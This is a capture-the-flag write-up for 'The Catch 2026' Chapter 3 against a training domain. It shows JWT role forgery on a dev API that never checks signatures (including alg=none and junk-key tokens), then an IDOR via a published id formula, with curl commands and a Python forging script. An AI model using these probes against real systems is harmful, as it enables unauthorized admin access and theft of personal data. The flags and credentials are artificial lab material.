- **Category:** Web / API — broken authentication (JWT), broken access control, IDOR
- **Entry point:** `http://theylietoyou.tcc/story-line` (issued account: `newWarrior / chAng3melaTer123`)
- **Root cause:** A development virtual host of the same API decodes JWTs without verifying the HMAC signature, so any claim in the token — including role — can be rewritten. An admin endpoint then publishes the arithmetic that turns a user id into the object ids of that user's private metadata.
- **Skills:** Virtual-host pivoting, JWT forgery, OpenAPI enumeration, object-id arithmetic / IDOR

```
F L A G — C H A P T E R 3
```

<p class="flag"><span>Flag</span><code>FLAG{Ugaa-S1zs-UwsE-uIUA}</code></p>

```
Accepted for Chapter 3 on the The Catch 2026 CTFd instance.
```

## The brief

An unknown perpetrator is discrediting the national research and education network from the domain `theylietoyou.tcc`, publishing unverified hoaxes and fake news. Law enforcement has been notified and wants as much information as possible. The stated starting point is `http://theylietoyou.tcc/story-line`.

The chapter is called Count with Me, and the name is the hint. Nothing here is brute-forced and nothing is guessed. The target hands over a formula, and the whole challenge is to do the arithmetic it describes against the right user.

## Step 0 — What Chapter 1 left on the table

Two things carry over. The first is connectivity: `.tcc` only resolves over the event VPN, which on this host runs inside a container because no OpenVPN client was installed (see the appendix). The second is the hint buried in the public OpenAPI document, in the description of the `TokenResponse` DTO:

```
$ curl -s http://api.theylietoyou.tcc/v3/api-docs \
    | jq -r '.components.schemas.TokenResponse.description'
JWT access token returned after successful authentication.
This JWT is also very important for our DEV environment
  (untraceable-dev.theylietoyou.tcc)!
FLAG{McUs-Wrjs-8MbE-SiIt}            <- Chapter 1's flag
```

“This JWT is also very important for our DEV environment” is the thread to pull. Note the chosen hostname: `untraceable-dev`.

## Step 1 — The story-line page hands over an account

`/story-line` is a client-side route, so curling it returns the same empty 495-byte SPA shell as every other path. The text lives in the JavaScript bundle, and it contains the credentials the police “obtained” for the investigation:

```
$ curl -s http://theylietoyou.tcc/assets/index-ubZeohZh.js \
    | grep -oE 'Username: [^"]+|Password: [^"]+'
Username: newWarrior
Password: chAng3melaTer123
```

The same page states the brief in plain words: the main suspect “stands out significantly from other participants”, and the hidden information is stored on other user accounts, not on the issued one. Both sentences matter later.

```
$ curl -s -X POST http://api.theylietoyou.tcc/api/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"newWarrior","password":"chAng3melaTer123"}'
{"accessToken":"eyJhbGciOiJIUzI1NiJ9...","tokenType":"Bearer",
 "expiresIn":900}
```

Decoding the payload shows exactly what the server will trust later:

```
{ "sub": "36",            <- our user id
  "aud": "tcc-api",
  "role": "AUTHOR",       <- authorisation is decided by this claim
  "iss": "http://api.theylietoyou.tcc",
  "exp": 1791272439, "iat": 1791271539,
  "jti": "b3fa76bf-...", "username": "newWarrior" }
header: {"alg":"HS256"}    signature: 32 bytes (HMAC-SHA256)
```

The self-registration route that Chapter 1 discovered has since been closed, so there is no second account to collect and no privilege to pick up that way:

```
$ curl -s -X POST http://api.theylietoyou.tcc/api/auth/register ...
{"status":501,"error":"Not Implemented",
 "message":"You do not need to create a new account. Keep on going."}
```

## Step 2 — AUTHOR is refused everywhere that matters

With a valid token the public endpoints open up, but every administrative route answers 403. The token is genuine. The role simply is not high enough. Note the difference from Chapter 1: 401 became 403, which confirms the token is being accepted and only the role check is failing.

```
/api/profile                      200   id 36, role AUTHOR
/api/dashboard                    200
/api/admin/users                  403
/api/admin/news                   403
/api/admin/conf                   403
/api/admin/flag                   403
/api/admin/users/{id}/meta/{mid}  403
POST /api/admin/impersonate/{id}  403
```

`/api/admin/impersonate/{userId}` is documented as “Get JWT tokens as any user (admin only)”. It would solve the chapter outright, but it is itself admin-only. The role claim is the one thing in the way, which is exactly what the Chapter 1 hint pointed at.

## Step 3 — The development virtual host is a separate deployment

`untraceable-dev.theylietoyou.tcc` is a CNAME to the same address, so it is an nginx virtual host rather than a separate machine. It is still a different build: it serves a different bundle hash, and nginx applies a different rate-limit policy to it:

```
               theylietoyou.tcc          untraceable-dev.theylietoyou.tcc
bundle         index-ubZeohZh.js         index-Ye1zfFzV.js
X-RateLimit    250r/m; burst=20          300r/m; burst=20
API host       api.theylietoyou.tcc      untraceable-dev-api.theylietoyou.tcc
```

Grepping the dev bundle for its backend gives the host the rest of the chapter runs against:

```
$ curl -s http://untraceable-dev.theylietoyou.tcc/assets/index-Ye1zfFzV.js \
    | grep -oE 'https?://[a-z0-9.-]+\.tcc'  | sort -u
http://untraceable-dev-api.theylietoyou.tcc
```

Diffing the two OpenAPI documents shows the dev API exposes the same operations with the same schemas: same code, different instance. That is the useful part. Whatever is weaker in dev is weaker in front of production's data model.

## Step 4 — The dev API never verifies the signature

The hint said the production JWT is “important for our DEV environment”, so the test is to replay it there and then start tampering. Flipping role from AUTHOR to ADMIN while leaving the original signature bytes untouched is the minimal probe:

```
header  = {"alg":"HS256"}                      (unchanged)
payload = {... "role":"ADMIN" ...}               (AUTHOR -> ADMIN)
sig     = the signature from the real token      (now invalid)
```

The same six tokens sent to both hosts separate the two deployments cleanly:

`Token variant api (prod) untraceable-dev-api (dev)`

original, role AUTHOR

- **`403`:** `403`

role ADMIN, original signature

- **`401`:** `200`

role ADMIN, empty signature

- **`401`:** `500`

role ADMIN, alg=none

- **`401`:** `200`

role ADMIN, signed with "secret"

- **`401`:** `200`

Production rejects every forged token with 401. Dev returns 200 for an invalid signature, for alg=none and for a signature made with an arbitrary key. It parses the claims and acts on them without ever checking that they are authentic. The 500 on an empty signature is the parser tripping over a malformed token, not a security control.

```
$ curl -s -H "Authorization: Bearer $FORGED" \
    http://untraceable-dev-api.theylietoyou.tcc/api/admin/users | head -c 120
[{"id":1,"userId":1,"username":"admin","role":"ADMIN", ...
36 accounts: id 1 = admin (ADMIN), ids 2-35 authors, id 36 = newWarrior
```

## Step 5 — /api/admin/conf publishes the counting rule

`/api/admin/conf` appears in the OpenAPI document with no summary and is not called by either frontend. With the forged token it returns the chapter in one object:

```
$ curl -s -H "Authorization: Bearer $FORGED" \
    http://untraceable-dev-api.theylietoyou.tcc/api/admin/conf
{"formula":"metaId = baseOffset + (userId * multiplier) + fieldOffset",
 "offsets":{"FirstName":11,"LastName":17,"Email":23,
             "Address":41,"Sex":53,"Data":99},
 "multiplier":1000,
 "baseOffset":154700}
```

This is what the chapter title refers to. The other admin route left undocumented in the spec is `GET /api/admin/users/{userId}/meta/{metaId}`, and the formula is the key that makes it usable. `metaId` is not a surrogate key to be enumerated, it is derived. The endpoint checks the pair strictly: a metaId belonging to a different user, or any id off the formula, returns 404:

```
GET /api/admin/users/17/meta/171741   200   (17 * 1000 + 41 + 154700)
GET /api/admin/users/17/meta/171742   404   (not on the formula)
GET /api/admin/users/17/meta/155799   404   (that id belongs to user 1)
```

## Step 6 — Counting towards the right user

The formula works for all 36 accounts, so the remaining question is whose metadata to read. The story-line brief said the suspect stands out significantly, and the article list settles it. Authorship is wildly uneven:

```
$ curl -s -H "Authorization: Bearer $FORGED" \
    '…/api/admin/news?page=0&size=200' \
  | jq -r '.content[].authorUsername' | sort | uniq -c | sort -rn
  10 ermartinez     <- user id 17, half of the whole site
   3 jsmith
   3 mjohnson
   2 fmitchell
   2 wbrown
```

`ermartinez` (user id 17, `elena.rodriguez@theylietoyou.tcc`) wrote 10 of the 20 articles, more than the next three authors combined. That is the account to count towards. The same request also confirms there are no draft articles hiding anything, and the issued newWarrior account has no metadata of its own, exactly as the brief warned.

## Step 7 — Do the arithmetic

For user 17 the base is `154700 + 17 x 1000 = 171700`, and each field is that base plus its own offset:

```
metaId
```

`Field Content`

FirstName Ermartinez

```
171711
```

LastName User

```
171717
```

Email elena.rodriguez@theylietoyou.tcc

```
171723
```

Address Gran Via 34 219, Barcelona, Spain ; FLAG{Ugaa-S1zs-UwsE-uIUA}

```
171741
```

Sex Trans

```
171753
```

Data base64 PNG, 59 298 bytes

```
171799
```

The flag is appended to the suspect's home address, a field no interface ever renders, reachable only by computing its id:

```
$ curl -s -H "Authorization: Bearer $FORGED" \
    http://untraceable-dev-api.theylietoyou.tcc/api/admin/users/17/meta/171741
{"userId":17,"metaId":171741,
 "content":"Gran Via 34 219, Barcelona, Spain ; FLAG{Ugaa-S1zs-UwsE-uIUA}",
 "metaKey":"Address","valid":true}
                                   F L A G — C H A P T E R 3
```

<p class="flag"><span>Flag</span><code>FLAG{Ugaa-S1zs-UwsE-uIUA}</code></p>

Sweeping all 216 ids the formula produces (36 users x 6 fields) returns 200 for every one of them and shows this is the only flag in the metadata store. A further exhaustive sweep of all 1 000 ids in user 17's block (171700–172699) returns exactly the six documented fields and 404 for the other 994, confirming there is no seventh hidden field.

## Why this works — and the lesson

A non-production deployment was given production's data but not production's security. The dev API decodes the token and reads its claims without verifying the HMAC. “Untraceable dev” is treated as a place where the rules are relaxed, but it is exposed on the same nginx, resolves on the same DNS and serves the same records. An environment is only as trusted as its weakest instance.

Authorisation was delegated to an attacker-controlled claim. The role lives in the token instead of being looked up from `sub` at request time. The moment signature verification fails open, every role check in the application fails with it. Deriving the role server-side from the subject would have contained this to an authentication bug.

The server published its own id-derivation scheme. Non-sequential metaIds are obscurity, not access control, and `/api/admin/conf` handed the obscurity away. The real defect is underneath: `/api/admin/users/{userId}/meta/{metaId}` validates that the pair is consistent but never that the caller is entitled to that user's data beyond a single role claim.

Scattered identity data is still identity data. Splitting a profile into numbered key/value rows made each row look harmless. Reassembled, the six rows are a full personal record — name, e-mail, home address and more — which is exactly what the investigation was after.

The move to take away: when a hint names a second environment, treat it as a separate security boundary and re-test the authentication primitives there from scratch. Replay the token, strip the signature, set `alg=none`, re-sign with a junk key. The four probes take a minute and the response codes tell you immediately whether the instance verifies anything at all.

## Carried forward to the next chapter

Counting out user 17's last field returns a 59 KB PNG rather than text, a cartoon turtle with wings. Its tEXt chunk carries a base64 comment, and the decoded value is a technique hint rather than a host (it does not resolve, and nginx has no virtual host for it):

```
$ echo c3RlZ2Fuby50aGV5bGlldG95b3UudGNj | base64 -d
stegano.theylietoyou.tcc
$ getent hosts stegano.theylietoyou.tcc
(NXDOMAIN)
```

Two further flags sit at the end of that thread and at the end of Step 4, both belonging to other chapters. I record them here so the trail is documented, not because they answer this one:

```
GET /api/admin/flag   (dev, forged ADMIN)   FLAG{nJd3-nn70-B55u-ld34}
LSB over all four RGBA channels of the PNG  FLAG{EcfI-bCKg-7x4I-nYlC}
  payload = 4-byte big-endian length (25) + the 25 ASCII bytes
```

## Appendix — reproduce from a clean machine

```
# 1. VPN inside a container (no OpenVPN client / no admin rights on host)
docker run -d --name tcc --cap-add=NET_ADMIN --device /dev/net/tun \
    alpine sleep infinity
docker cp ctfd_ovpn.ovpn tcc:/work/ctfd_ovpn.ovpn
docker exec tcc sh -c 'apk add --no-cache openvpn curl jq grep'
docker exec tcc sh -c 'openvpn --config /work/ctfd_ovpn.ovpn --daemon \
                         --log /tmp/vpn.log; sleep 8'
docker exec tcc sh -c "grep -oE 'dhcp-option DNS [0-9.]+' /tmp/vpn.log \
    | awk '{print \$3}' | sed 's/^/nameserver /' > /etc/resolv.conf"
# 2. Log in with the account from /story-line.  jq runs INSIDE the
#    container - the host does not need it.
TOK=$(docker exec tcc sh -c "curl -s -X POST \
    http://api.theylietoyou.tcc/api/auth/login \
    -H 'Content-Type: application/json' \
    -d '{\"username\":\"newWarrior\",\
         \"password\":\"chAng3melaTer123\"}' \
  | jq -r .accessToken")
# 3. Rewrite role -> ADMIN, keep the original signature (dev does not check it)
FORGED=$(python - "$TOK" <<'PY'
import base64, json, sys
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b'=').decode()
h, p, s = sys.argv[1].split('.')
pl = json.loads(base64.urlsafe_b64decode(p + '=' * (-len(p) % 4)))
pl['role'] = 'ADMIN'
print(f"{h}.{b(json.dumps(pl, separators=(',', ':')).encode())}.{s}")
PY
)
# 4. Read the formula, then count to user 17's Address field
D=http://untraceable-dev-api.theylietoyou.tcc
docker exec tcc curl -s -H "Authorization: Bearer $FORGED" $D/api/admin/conf
# metaId = 154700 + 17*1000 + 41 = 171741
docker exec tcc curl -s -H "Authorization: Bearer $FORGED" \
    $D/api/admin/users/17/meta/171741 | grep -oE 'FLAG\{[^}]+\}'
FLAG{Ugaa-S1zs-UwsE-uIUA}
```

> Note for Windows / Git Bash: MSYS rewrites arguments that look like Unix paths, so `--device /dev/net/tun` and any docker cp target such as `tcc:/tmp/x` get mangled into Windows paths. Prefix those commands with `MSYS_NO_PATHCONV=1`. The access token also expires after 900 seconds, so long enumeration sweeps need the login and the forge step repeated.
